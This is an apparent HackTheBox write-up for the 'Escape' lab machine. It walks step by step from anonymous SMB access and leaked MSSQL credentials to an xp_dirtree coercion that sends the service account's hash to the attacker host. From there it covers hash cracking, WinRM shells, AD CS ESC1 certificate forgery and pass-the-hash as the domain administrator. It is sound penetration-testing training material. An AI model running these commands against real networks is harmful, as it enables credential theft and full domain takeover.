---
title: "Escape HackTheBox Writeup: MSSQL Coercion and AD CS ESC1"
description: >-
  Escape HackTheBox Medium Windows machine writeup covering SMB enumeration,
  MSSQL credential discovery, NTLM capture, WinRM access, SQL log credential
  recovery, and AD CS ESC1 abuse.
icon: microsoft
---

# Escape HackTheBox Writeup: MSSQL Coercion and AD CS ESC1

{% embed url="https://app.hackthebox.com/machines/escape" %}

{% hint style="warning" %}
**Skills:**&#x20;

* Active Directory enumeration
* MSSQL
* NTLM coercion
* credential recovery
* AD CS ESC1.
{% endhint %}

## Reconnaissance

Create a local workspace and confirm that the target is reachable.

{% code overflow="wrap" %}
```bash
mkdir {nmap,content,scripts,exploit}
ping -c 1 10.129.228.253
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1918).png" alt=""><figcaption></figcaption></figure>

Run a full TCP port scan.

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn --min-rate 2000 -vvv 10.129.228.253 -oG allPorts
```
{% endcode %}

* 53,88,135,139,389,445,464,593,636,1433,3268,3269,5985,9389,49667,49693,49694,49706,49716,49744

<figure><img src="../../.gitbook/assets/image (1919).png" alt=""><figcaption></figcaption></figure>

Run service and version detection against the discovered ports.

{% code overflow="wrap" %}
```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,1433,3268,3269,5985,9389,49667,49693,49694,49706,49716,49744 10.129.228.253 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1920).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1921).png" alt=""><figcaption></figcaption></figure>

Add the domain controller and domain to `/etc/hosts`.

{% code overflow="wrap" %}
```bash
echo '10.129.228.253 sequel.htb dc.sequel.htb' >> /etc/hosts
```
{% endcode %}

### Initial access

Anonymous SMB access exposes the `Public` share.

{% code overflow="wrap" %}
```bash
smbmap -H "10.129.228.253" -u 'guest'
smbclient "//10.129.228.253/Public" -N
```
{% endcode %}

The share contains `SQL Server Procedures.pdf`.

<figure><img src="../../.gitbook/assets/image (1922).png" alt=""><figcaption></figcaption></figure>

The document provides database access guidance and credentials.

> SQL Server Procedures Since last year we've got quite few accidents with our SQL Servers (looking at you Ryan, with your instance on the DC, why should you even put a mock instance on the DC?!). So Tom decided it was a good idea to write a basic procedure on how to access and then test any changes to the database. Of course none of this will be done on the live server, we cloned the DC mockup to a dedicated server. Tom will remove the instance from the DC as soon as he comes back from his vacation. The second reason behind this document is to work like a guide when no senior can be available for all juniors. Accessing from Domain Joined machine
>
> 1. Use SQL Management Studio specifying "Windows" authentication which you can donwload here: https://learn.microsoft.com/en-us/sql/ssms/download-sql-server-management-studio-ssms?view=sql-server-ver16
> 2. In the "Server Name" field, input the server name.
> 3. Specify "Windows Authentication" and you should be good to go.
> 4. Access the database and make that you need. Everything will be resynced with the Live server overnight. Accessing from non domain joined machine Accessing from non domain joined machines can be a little harder. The procedure is the same as the domain joined machine but you need to spawn a command prompt and run the following command: cmdkey /add:".sequel.htb" /user:"sequel\<userame>" /pass: . Follow the other steps from above procedure. If any problem arises, please send a mail to Brando
>
> Bonus\
> For new hired and those that are still waiting their users to be created and perms assigned, can sneak a peek at the Database with\
> user PublicUser and password GuestUserCantWrite1 .\
> Refer to the previous guidelines and make sure to switch the "Windows Authentication" to "SQL Server Authentication"

The document also identifies a domain user:

* brandon.brown@sequel.htb

It provides SQL Server credentials:

* PublicUser
* GuestUserCantWrite1

<figure><img src="../../.gitbook/assets/image (1924).png" alt=""><figcaption></figcaption></figure>

Validate the credentials against SMB. `PublicUser` is a valid domain account, but it has guest-level SMB access.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.253 -u PublicUser -p GuestUserCantWrite1
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1925).png" alt=""><figcaption></figcaption></figure>

Connect to MSSQL with the recovered SQL Server credentials.

{% code overflow="wrap" %}
```bash
mssqlclient.py "$DOMAIN"/"$USER":"$PASSWORD"@"$TARGET"

mssqlclient.py sequel.htb/PublicUser:GuestUserCantWrite1@10.129.228.253
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1927).png" alt=""><figcaption></figcaption></figure>

List the available databases.

{% code overflow="wrap" %}
```sql
SELECT name, SUSER_SNAME(owner_sid) AS owner FROM sys.databases;
```
{% endcode %}

The default system databases are present and owned by `sa`:

* master
* tempdb
* model
* msdb

Direct command execution is unavailable.

{% code overflow="wrap" %}
```bash
enable_xp_cmdshell   # this enables xp_cmdshell
xp_cmdshell whoami   # whoami command works
```
{% endcode %}

`PublicUser` does not have the permissions required to enable `xp_cmdshell`.

<figure><img src="../../.gitbook/assets/image (1928).png" alt=""><figcaption></figcaption></figure>

However, `xp_dirtree` can coerce the SQL Server service account to authenticate to our host.

Start Responder on the VPN interface.

{% code overflow="wrap" %}
```bash
responder -I tun0 -v
```
{% endcode %}

From MSSQL, request a nonexistent UNC path. The server attempts SMB authentication, which captures the service account's NetNTLMv2 hash.

{% code overflow="wrap" %}
```bash
xp_dirtree '\\10.10.15.2\doesnotexist'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1929).png" alt=""><figcaption></figcaption></figure>

Crack the captured hash with a wordlist.

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

This recovers the password:

* REGGIE1234ronnie

<figure><img src="../../.gitbook/assets/image (1930).png" alt=""><figcaption></figcaption></figure>

### Domain enumeration

Validate the `sql_svc` credentials and confirm that WinRM is available.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.228.253 -u sql_svc -p REGGIE1234ronnie

nxc winrm 10.129.228.253 -u sql_svc -p REGGIE1234ronnie
```
{% endcode %}

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.228.253 -u sql_svc -p REGGIE1234ronnie
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1931).png" alt=""><figcaption></figcaption></figure>

Enumerate domain users with `rpcclient`.

{% code overflow="wrap" %}
```bash
rpcclient -U "sql_svc" 10.129.228.253

enumdomusers
```
{% endcode %}

> Administrator\
> Guest\
> krbtgt\
> Tom.Henn\
> Brandon.Brown\
> Ryan.Cooper\
> sql\_svc\
> James.Roberts\
> Nicole.Thompson

List domain groups as well.

{% code overflow="wrap" %}
```bash
enumdomgroups
```
{% endcode %}

> group:\[Enterprise Read-only Domain Controllers] rid:\[0x1f2]\
> group:\[Domain Admins] rid:\[0x200]\
> group:\[Domain Users] rid:\[0x201]\
> group:\[Domain Guests] rid:\[0x202]\
> group:\[Domain Computers] rid:\[0x203]\
> group:\[Domain Controllers] rid:\[0x204]\
> group:\[Schema Admins] rid:\[0x206]\
> group:\[Enterprise Admins] rid:\[0x207]\
> group:\[Group Policy Creator Owners] rid:\[0x208]\
> group:\[Read-only Domain Controllers] rid:\[0x209]\
> group:\[Cloneable Domain Controllers] rid:\[0x20a]\
> group:\[Protected Users] rid:\[0x20d]\
> group:\[Key Admins] rid:\[0x20e]\
> group:\[Enterprise Key Admins] rid:\[0x20f]\
> group:\[DnsUpdateProxy] rid:\[0x44e]

<figure><img src="../../.gitbook/assets/image (1934).png" alt=""><figcaption></figcaption></figure>

Collect Active Directory data with BloodHound.

{% code overflow="wrap" %}
```bash
bloodhound-python -u 'sql_svc' -p 'REGGIE1234ronnie' -d sequel.htb -dc dc.sequel.htb -ns 10.129.228.253 -c All --zip
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1940).png" alt=""><figcaption></figcaption></figure>

### User access

Review the SQL Server error logs.

{% code overflow="wrap" %}
```bash
type "C:/SQLServer/Logs/ERRORLOG.BAK"
```
{% endcode %}

The logs reveal that Ryan entered a password in the username field:

* Ryan.Cooper
* NuclearMosquito3

<figure><img src="../../.gitbook/assets/image (1941).png" alt=""><figcaption></figcaption></figure>

The credentials are valid for WinRM.

{% code overflow="wrap" %}
```bash
nxc winrm 10.129.228.253 -u Ryan.Cooper -p NuclearMosquito3
evil-winrm -i 10.129.228.253 -u Ryan.Cooper -p NuclearMosquito3
```
{% endcode %}

Retrieve the user flag.

<figure><img src="../../.gitbook/assets/image (1958).png" alt=""><figcaption></figcaption></figure>

`Ryan.Cooper` belongs to the **Certificate Service DCOM Access** group.

<figure><img src="../../.gitbook/assets/image (1968).png" alt=""><figcaption></figcaption></figure>

### Active Directory Certificate Services

Identify vulnerable certificate templates with Certipy.

{% code overflow="wrap" %}
```bash
certipy find -u 'Ryan.Cooper@sequel.htb' -p 'NuclearMosquito3' -dc-ip 10.129.228.253 -vulnerable -stdout
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1988).png" alt=""><figcaption></figcaption></figure>

The `UserAuthentication` template is vulnerable to ESC1. Request a certificate for the domain administrator by supplying the administrator UPN.

```bash
# Request a certificate for the domain administrator
certipy req \
  -u 'Ryan.Cooper@sequel.htb' \
  -p 'NuclearMosquito3' \
  -dc-ip 10.129.228.253 \
  -target 10.129.228.253 \
  -ca 'sequel-DC-CA' \
  -template 'UserAuthentication' \
  -upn 'administrator@sequel.htb'
```

<figure><img src="../../.gitbook/assets/image (2003).png" alt=""><figcaption></figcaption></figure>

```bash
# Authenticate with the certificate to obtain a TGT and NTLM hash
certipy auth \
  -pfx 'administrator.pfx' \
  -username 'administrator' \
  -domain 'sequel.htb' \
  -dc-ip 10.129.228.253
```

Synchronize the local clock with the domain controller before authenticating.

{% code overflow="wrap" %}
```bash
sudo ntpdate 10.129.228.253
```
{% endcode %}

Authenticate with the generated certificate and recover the administrator NTLM hash.

{% code overflow="wrap" %}
```bash
certipy auth \             
  -pfx administrator.pfx \
  -dc-ip 10.129.228.253
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2011).png" alt=""><figcaption></figcaption></figure>

Use the administrator hash to connect over WinRM and retrieve the root flag.

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.228.253 -u Administrator -H 'a52f78e4c751e5f5e17e1e9f3e58f4ee'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2013).png" alt=""><figcaption></figcaption></figure>
